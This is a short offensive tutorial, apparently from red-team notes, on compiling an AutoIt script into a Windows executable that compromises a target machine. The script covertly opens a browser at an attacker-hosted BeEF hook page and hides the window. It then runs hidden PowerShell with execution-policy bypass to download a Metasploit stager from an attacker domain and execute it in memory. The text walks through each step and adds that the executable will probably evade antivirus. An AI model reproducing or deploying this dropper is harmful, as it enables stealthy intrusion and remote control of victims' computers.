# AutoIt

AutoIt helps you automate multiple steps into a single script that can be compiled into a single .exe !  
Download at <https://www.autoitscript.com/site/autoit/downloads/>

# Execution

AutoIt is a freeware BASIC-like scripting language designed for automating the Windows GUI and general scripting. Once you install AutoIt, open a notepad and write the following AutoIt script. Then, save it as a .au3 file. Finally, right click on it and select “Compile Script (x86)”

```
$path = "C:\Program Files (x86)\Firefox Developer Edition\"
$path1 = "C:\Windows\SysWOW64\WindowsPowerShell\v1.0\"
ShellExecute($path & "firefox.exe", "https://attacker.domain/beef.html", "", "", @SW_HIDE)
WinWait("[TITLE:Firefox Developer Edition]")
WinSetState ("[LAST]", "", @SW_HIDE)
ShellExecute($path1 & "powershell.exe", "-ep Bypass -W Hidden -c """"(new-object Net.WebClient).DownloadString('https://attacker.domain/metasploit_stager.ps1') | iex""""", "", "", @SW_HIDE)
```

The AutoIt script above performs the following:

1. Targets Firefox Developer Edition.
2. Uses the 32bit version of PowerShell
3. Spawns a Firefox browser and loads a web page using ShellExecute. Once Firefox is spawned, it is hidden in the background via the WinWait and WinSetState commands. Actually, those two commands instruct the target’s computer that whenever a window comes up with the title “Firefox Developer Edition” (the default title of Firefox Developer Edition), put it in the background and keep it running.
4. PowerShell is called using ShellExecute and the stager is loaded and executed in the target’s memory.

Executable itself will probably evade AV.  
Of course, the payloads might not.